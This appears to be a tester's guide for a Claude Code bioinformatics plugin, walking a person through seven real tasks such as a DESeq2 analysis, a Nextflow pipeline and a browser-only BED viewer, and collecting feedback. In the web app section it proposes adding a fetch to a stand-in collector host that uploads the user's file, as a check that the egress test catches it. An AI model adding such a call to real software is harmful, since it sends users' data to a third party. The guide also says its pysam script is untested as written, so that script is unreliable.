# Try Bio Skills on one real task (about 45 minutes)

Every test so far was simulated: an agent played the user. This page is for a person to try one kind of work with a real question tool and report what happened.

## Before you start

1. Install: `claude plugin install bio-skills --marketplace antunderwood/bio-skills` (skills are then namespaced, for example `/bio-skills:bio-grill`), or clone the repo and symlink `skills/*` into `~/.claude/skills/` for the short names.
2. Use a scratch git repo with no remote. Do not use data you cannot share.
3. Note the time you start, and keep a tally of every question the agent asks you.
4. Tools used below: `git`, `uv`, `curl`, and per kind `docker`, `nextflow`, `cargo`, `gh`, `node` and `npm`. R is not needed (the examples use Python).

## Common start for every example

```bash
mkdir -p ~/bio-skills-trial/<kind> && cd ~/bio-skills-trial/<kind>
git init
mkdir dl                 # downloads go here; treat them as untrusted data
printf 'dl/\n.venv/\n' > .gitignore
claude                   # start Claude Code in this folder
```

In Claude Code, start as the example says: run `/bio-setup` first for the Package, Rust tool, Pipeline, Maintenance and Web app examples (it records the project type, data policy and reviewer, and `/bio-grill` stops without it unless you take the light path), and go straight to `/bio-grill` for the Analysis and Reproduction examples, where the light path is offered. Paste the request given under each example after `/bio-grill`. Accept the light path if it is offered and you think it fits. Where a step says "run", you can also ask the agent to run it.

## 1. Analysis then figure: pasilla knock-down

```bash
cd dl
curl -fLO https://bioconductor.org/packages/release/data/experiment/src/contrib/pasilla_1.40.0.tar.gz
tar -xzf pasilla_1.40.0.tar.gz
cd ..
uv init --bare
uv add pydeseq2 pandas matplotlib
```

The version in the file name moves with each Bioconductor release: if the download returns 404, take the current `pasilla_*.tar.gz` from https://bioconductor.org/packages/release/data/experiment/src/contrib/. The count and annotation tables are plain text under `dl/pasilla/inst/extdata/`.

Start at `/bio-grill`. Request to paste: "Is there a difference in gene expression between the knock-down and control samples in the pasilla dataset, and make me a publication-quality figure for the main result."

Then follow the hand-offs it suggests: `/bio-explore`, then `/bio-figure`.

## 2. Reproduction: Himes 2014 airway data

```bash
cd dl
curl -fLO https://bioconductor.org/packages/release/data/experiment/src/contrib/airway_1.32.0.tar.gz
tar -xzf airway_1.32.0.tar.gz
curl -fL -o himes_table_s3.docx "https://journals.plos.org/plosone/article/file?type=supplementary&id=10.1371/journal.pone.0099625.s014"
cd ..
uv init --bare
uv add pydeseq2 pandas rdata python-docx
```

Notes: the airway counts are in an S4 `.RData` object that `pyreadr` cannot read, so use `rdata`; the object has no row names, so take gene order from its own metadata and confirm it with positive-control genes (DUSP1, KLF15, FKBP5, PER1 should be up after dexamethasone). Table S3 downloads as a Word file; read its tables with `python-docx`. The version in the file name moves with each Bioconductor release.

Start at `/bio-grill`. Request to paste: "Reproduce the main differential expression result of Himes et al. 2014 (PLoS ONE, PMID 24926665, PMC4057123): the dexamethasone-responsive genes in airway smooth muscle cells, GEO GSE52778. Start from processed gene counts, not reads."

Then `/bio-explore` (it enters reproduction mode and asks you to fix the tolerance before running).

## 3. Pipeline: Nextflow on the nf-core sarscov2 test data

Needs `nextflow` and a running Docker daemon.

```bash
SHA=56591d0269db196203af3b0cb2191da22384d24a   # nf-core/test-datasets, pinned; do not clone the 35 GB repo
BASE=https://raw.githubusercontent.com/nf-core/test-datasets/$SHA/data/genomics/sarscov2
cd dl
curl -fLO $BASE/genome/genome.fasta
curl -fLO $BASE/illumina/fastq/test_1.fastq.gz
curl -fLO $BASE/illumina/fastq/test_2.fastq.gz
cd ..
docker info > /dev/null && echo "docker ok"
nextflow -version | head -3
```

Run `/bio-setup` first, then `/bio-grill`. Request to paste: "Build a small Nextflow pipeline that takes a sample sheet of paired-end FASTQ files, aligns them to the SARS-CoV-2 reference, and reports per-sample mapped read counts." Record the data SHA above in the scoping note.

Then the full route: `/bio-spec`, `/bio-tickets`, `/bio-implement` for ticket 1. Expect `nextflow run . -profile test,docker --outdir results_test` to take seconds once images are cached, and a cold image pull to take longer. On an arm64 Mac the images run emulated.

## 4. Package: score a VCF against a GIAB truth slice

```bash
cd dl
B=https://ftp-trace.ncbi.nlm.nih.gov/ReferenceSamples/giab/release/AshkenazimTrio/HG002_NA24385_son/NISTv4.2.1/GRCh38
curl -fLO $B/HG002_GRCh38_1_22_v4.2.1_benchmark_noinconsistent.bed      # about 11.5 MB
cd ..
uv init --bare
uv add pysam
cd dl
uv run python - <<'EOF'
import pysam
# fetch only chr20:1-2,000,000 from the remote 156 MB VCF; pysam also downloads the .tbi index into this folder
url = "https://ftp-trace.ncbi.nlm.nih.gov/ReferenceSamples/giab/release/AshkenazimTrio/HG002_NA24385_son/NISTv4.2.1/GRCh38/HG002_GRCh38_1_22_v4.2.1_benchmark.vcf.gz"
vcf = pysam.VariantFile(url)
out = pysam.VariantFile("truth_chr20_slice.vcf", "w", header=vcf.header)
for rec in vcf.fetch("chr20", 0, 2_000_000):
    out.write(rec)
out.close()
EOF
cd ..
```

This slice-fetch script was adapted from what the test agents did and has not been run exactly as written; fix it if the remote fetch fails. Check the GIAB site yourself for the licence terms (they were not confirmed).

Run `/bio-setup` first, then `/bio-grill`. Request to paste: "Build a small Python package with a CLI that compares a query VCF against the GIAB HG002 truth set within the confident regions and reports precision and recall for SNVs and indels. Use only the chr20 slice in dl/." The skills will ask you for a query VCF: have the agent build one from the truth slice with known deliberate changes, so the expected precision and recall are exact.

Then `/bio-spec`, `/bio-tickets`, `/bio-implement` for ticket 1.

## 5. Rust tool: port `samtools flagstat`

Needs `cargo` and a running Docker daemon (for the reference tool).

```bash
REF=quay.io/biocontainers/samtools:1.21--h50ea8bc_0
docker pull --platform linux/amd64 $REF
T=https://raw.githubusercontent.com/samtools/samtools/1.21/test
cd dl
curl -fLO $T/mpileup/1read.bam
curl -fLO $T/dat/test_input_1_a.bam
cd ..
docker run --rm --platform linux/amd64 -v "$PWD/dl:/data" $REF samtools flagstat /data/1read.bam
cargo --version
```

Use files from a pinned tag (1.21 above), choose only well-formed BAMs (some samtools test files are deliberately malformed), and record the container image and tag with its digest in your notes. On an arm64 Mac the reference runs emulated and is slow on large sweeps.

Run `/bio-setup` first, then `/bio-grill`. Request to paste: "Port samtools flagstat to a small Rust CLI that gives identical output on well-formed BAM files."

Then `/bio-spec`, `/bio-tickets` (for a port, ticket 1 is the characterisation harness that runs the pinned reference), and `/bio-implement`.

## 6. Maintenance: a real bug in a small repo

```bash
git clone --depth 1 https://github.com/mdshw5/pyfaidx dl/pyfaidx
gh issue list --repo mdshw5/pyfaidx --state open        # read-only; pick a wrong-answer bug and re-check it still reproduces
cd dl/pyfaidx && uv venv && uv pip install -e . pytest && cd ../..
```

Issues get closed and claims go stale: one issue used in testing was already closed and declined, and another claimed failures that no longer occurred. The first thing `/bio-grill` should do is re-run the cited claim against the current code. If nothing there suits you, use a small repo you maintain with a bug you know. Work in the clone (or copy it out of `dl/` so your own git repo tracks it) and do not contact the upstream maintainers.

Run `/bio-setup` first (or take the light path if the fix is small), then `/bio-grill`. Request to paste: "pyfaidx issue <number>: <one-line symptom>. Fix it without changing any other behaviour." Use the issue you picked.

Then `/bio-spec` (or `/bio-tickets` directly for a small fix), whose first ticket should be the characterisation harness, then `/bio-implement`.

## 7. Web app: a BED interval summary that never uploads your file

Needs `node` (22 or later) and `npm`. The app is a static page that reads a small BED file in the browser, so the test data is a hand-written toy file with no real records.

```bash
node --version && npm --version
printf 'node_modules/\ndist/\ntest-results/\n' >> .gitignore
printf '#build=toy1\nchr1\t0\t1\tfirst\t0\t+\nchr1\t100\t200\tmid\t0\t-\nchr1\t999\t1000\tlast\t0\t+\nchr2\t0\t10\tc\t0\t.\n' > dl/example.bed
npm create vite@latest . -- --template react-ts   # scaffold; the agent will delete the demo
npm install
npx playwright install chromium                   # about 100 MB, needs network once
```

If `npm create vite` asks about a non-empty folder, choose to ignore the existing files. Run `/bio-setup` first (project type `webapp`), then `/bio-grill`. Request to paste: "Build a static, client-side web app where I drop a BED file and it shows the number of intervals, the total bases covered and the intervals drawn on a 1,000 base toy contig. The file must never leave the browser. Use dl/example.bed as the first fixture; the genome build is the toy build in its first line."

Then `/bio-spec`, `/bio-tickets` (ticket 1 is the tracer: scaffold, load the fixture, show one number) and `/bio-implement` for ticket 1. When ticket 1 is done, check it yourself:

```bash
npm ci                 # CI uses the lock file, never npm install
npm test               # Vitest
npm run build          # tsc && vite build, output in dist/
npm run e2e            # the Playwright egress test against the built app
cat .nvmrc             # the Node version the Pages workflow will use
```

Expect the egress test to finish in seconds and to go red if you add a deliberate third-party request (for example a `fetch("https://collector.example.invalid/upload", ...)` in the file handler) and rebuild. If it stays green with that line in, tell the maintainer: that is the most important failure this workflow can have. Do not push to GitHub Pages as part of the trial.

## While you work, write down

- Each question you were asked that you did not need to answer, or that was asked twice.
- Each time you had to correct the agent, and what you told it (this is the most useful signal).
- Anything the skills made you do that you would normally skip, and anything you would normally do that they did not mention.
- Whether the agent ever put restricted-looking data, sample IDs or records into its output.

## When you finish

Answer these in a few lines each:

1. Task, kind of work, and whether you took the light path.
2. Total time, and your estimate of how long you would have taken without the skills.
3. Number of questions you answered.
4. Did it catch anything you might have missed (a bug, a confound, a convention error)?
5. What was overhead you would cut?
6. Would you use it again for this kind of task? Why or why not?

Send the answers to the maintainer, with the scoping note, lab log or ADRs the run produced if you are happy to share them.
